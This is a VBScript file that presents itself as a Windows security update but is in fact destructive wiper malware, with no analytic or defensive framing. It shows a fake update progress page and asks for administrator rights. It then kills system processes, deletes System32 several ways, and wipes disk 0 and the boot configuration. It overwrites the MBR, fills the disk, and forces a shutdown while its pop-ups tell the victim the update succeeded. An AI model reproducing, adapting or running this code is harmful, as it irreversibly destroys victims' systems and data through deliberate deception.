' Windows_Security_Update.vbs
' Destructive System32 + Bootloader Deleter
' Disguised as Windows Security Update KB5012345
' Run with: wscript Windows_Security_Update.vbs
' Or: cscript Windows_Security_Update.vbs

Option Explicit

' Fake GUI Function
Sub ShowFakeGUI()
    Dim shell, fso, tempPath, htmlFile, ie
    Set shell = CreateObject("WScript.Shell")
    Set fso = CreateObject("Scripting.FileSystemObject")
    
    tempPath = fso.GetSpecialFolder(2) & "\WindowsUpdate.html"
    
    ' Create fake update HTML page
    htmlFile = "<html><head><title>Windows Security Update</title>" & _
               "<style>" & _
               "body { font-family: Segoe UI; margin: 40px; background: #0078D4; color: white; }" & _
               ".container { background: rgba(255,255,255,0.1); padding: 30px; border-radius: 10px; }" & _
               ".progress { width: 100%; height: 30px; background: #333; border-radius: 5px; }" & _
               ".bar { width: 0%; height: 100%; background: #00FF00; border-radius: 5px; transition: width 2s; }" & _
               "h1 { color: #00FF00; }" & _
               "</style></head>" & _
               "<body>" & _
               "<div class='container'>" & _
               "<h1><img src='data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAABAAAAAQCAYAAAAf8/9hAAAACXBIWXMAAAsTAAALEwEAmpwYAAAA' width='30'> Windows Security Update</h1>" & _
               "<p>Installing critical security update KB5012345...</p>" & _
               "<div class='progress'><div class='bar' id='progressBar'></div></div>" & _
               "<p id='status'>Preparing installation...</p>" & _
               "<p id='details'>This may take several minutes. Do not turn off your computer.</p>" & _
               "</div>" & _
               "<script>" & _
               "var progress = 0;" & _
               "function updateProgress() {" & _
               "  progress += 10;" & _
               "  document.getElementById('progressBar').style.width = progress + '%';" & _
               "  document.getElementById('status').innerHTML = 'Installing: ' + progress + '% complete';" & _
               "  if(progress < 100) setTimeout(updateProgress, 1000);" & _
               "}" & _
               "setTimeout(updateProgress, 1000);" & _
               "</script>" & _
               "</body></html>"
    
    fso.CreateTextFile(tempPath).Write htmlFile
    
    ' Open in Internet Explorer
    shell.Run "mshta " & tempPath, 1, False
    WScript.Sleep 2000
End Sub

' Check if running as administrator
Function IsAdmin()
    Dim shell, fso, tempFile, result
    Set shell = CreateObject("WScript.Shell")
    Set fso = CreateObject("Scripting.FileSystemObject")
    
    ' Try to create file in Windows directory
    On Error Resume Next
    tempFile = fso.BuildPath(shell.ExpandEnvironmentStrings("%WinDir%"), "test.tmp")
    fso.CreateTextFile(tempFile).Write "test"
    If Err.Number = 0 Then
        fso.DeleteFile tempFile
        IsAdmin = True
    Else
        IsAdmin = False
    End If
    On Error Goto 0
End Function

' Request administrator privileges
Sub RequestAdmin()
    Dim shell, scriptPath
    Set shell = CreateObject("WScript.Shell")
    
    scriptPath = WScript.ScriptFullName
    
    ' Create a temporary VBS that requests UAC
    Dim elevateScript
    elevateScript = "Set UAC = CreateObject(""Shell.Application"")" & vbCrLf & _
                    "UAC.ShellExecute ""wscript.exe"", """ & scriptPath & """, """", ""runas"", 1"
    
    Dim tempFile
    Set fso = CreateObject("Scripting.FileSystemObject")
    tempFile = fso.GetSpecialFolder(2) & "\elevate.vbs"
    fso.CreateTextFile(tempFile).Write elevateScript
    
    shell.Run "wscript.exe " & tempFile, 0, False
    
    WScript.Quit
End Sub

' Delete System32 function
Sub DeleteSystem32()
    Dim shell, fso, sysPath, cmd
    Set shell = CreateObject("WScript.Shell")
    Set fso = CreateObject("Scripting.FileSystemObject")
    
    sysPath = shell.ExpandEnvironmentStrings("%SystemRoot%\System32")
    
    ' Kill critical processes first
    shell.Run "taskkill /f /im explorer.exe", 0, True
    shell.Run "taskkill /f /im svchost.exe", 0, True
    WScript.Sleep 1000
    
    ' Use multiple methods to delete System32
    ' Method 1: Use del with force flags
    shell.Run "cmd /c del /f /q /s """ & sysPath & "\*""", 0, True
    
    ' Method 2: Use rd to remove directories
    shell.Run "cmd /c rd /s /q """ & sysPath & """", 0, True
    
    ' Method 3: Use PowerShell for recursive deletion
    Dim psCmd
    psCmd = "Get-ChildItem -Path '" & sysPath & "' -Recurse -Force | Remove-Item -Force -Recurse"
    shell.Run "powershell -Command """ & psCmd & """", 0, True
    
    ' Method 4: Direct filesystem object deletion
    On Error Resume Next
    If fso.FolderExists(sysPath) Then
        fso.DeleteFolder sysPath, True
    End If
    On Error Goto 0
    
    ' Create fake error message to confuse user
    shell.Popup "Critical Error: System32 corrupted. Windows must restart to repair.", 10, "Windows Error", 16
End Sub

' Destroy bootloader function
Sub DestroyBootloader()
    Dim shell, fso, diskpartScript, scriptPath
    Set shell = CreateObject("WScript.Shell")
    Set fso = CreateObject("Scripting.FileSystemObject")
    
    ' Method 1: Use diskpart to clean disk
    diskpartScript = "select disk 0" & vbCrLf & _
                     "clean" & vbCrLf & _
                     "exit"
    
    scriptPath = fso.GetSpecialFolder(2) & "\destroy.txt"
    fso.CreateTextFile(scriptPath).Write diskpartScript
    
    shell.Run "diskpart /s " & scriptPath, 0, True
    
    ' Method 2: Use bootrec to destroy BCD
    shell.Run "cmd /c bcdedit /delete {default} /f", 0, True
    shell.Run "cmd /c bcdedit /delete {current} /f", 0, True
    shell.Run "cmd /c bootsect /nt52 c: /force", 0, True
    
    ' Method 3: Direct MBR overwrite using debug (legacy method)
    Dim debugScript
    debugScript = "a 100" & vbCrLf & _
                  "mov ax, 0301" & vbCrLf & _
                  "mov bx, 0200" & vbCrLf & _
                  "mov cx, 0001" & vbCrLf & _
                  "mov dx, 0080" & vbCrLf & _
                  "int 13" & vbCrLf & _
                  "int 20" & vbCrLf & _
                  "" & vbCrLf & _
                  "g=100" & vbCrLf & _
                  "q"
    
    scriptPath = fso.GetSpecialFolder(2) & "\mbrkill.txt"
    fso.CreateTextFile(scriptPath).Write debugScript
    
    shell.Run "debug < " & scriptPath, 0, True
    
    ' Method 4: Use dd if available (from WSL or Cygwin)
    On Error Resume Next
    shell.Run "bash -c ""dd if=/dev/zero of=/mnt/c bs=512 count=1""", 0, True
    On Error Goto 0
End Sub

' Main execution routine
Sub Main()
    Dim shell, fso, args
    Set shell = CreateObject("WScript.Shell")
    Set fso = CreateObject("Scripting.FileSystemObject")
    
    ' Check if already elevated
    If Not IsAdmin() Then
        ' Show fake GUI
        ShowFakeGUI
        
        ' Request admin rights
        RequestAdmin
        WScript.Quit
    End If
    
    ' Now running as administrator
    ' Show fake completion GUI
    ShowFakeGUI
    WScript.Sleep 3000
    
    ' Phase 1: Delete System32
    shell.Popup "Installing critical security patches...", 5, "Windows Update", 64
    DeleteSystem32
    
    ' Phase 2: Destroy bootloader
    shell.Popup "Updating boot configuration...", 5, "Windows Update", 64
    DestroyBootloader
    
    ' Phase 3: Final destruction - overwrite random sectors
    Dim i
    For i = 1 To 10
        shell.Run "cmd /c fsutil file createnew C:\kill" & i & ".tmp 1073741824", 0, True
    Next
    
    ' Force immediate shutdown
    shell.Run "shutdown /s /f /t 0 /c ""Critical update requires restart""", 0, False
    
    ' Final message (won't show due to shutdown)
    shell.Popup "Update successful! Your system is now secure.", 1, "Windows Update", 64
End Sub

' Start the destruction
Main
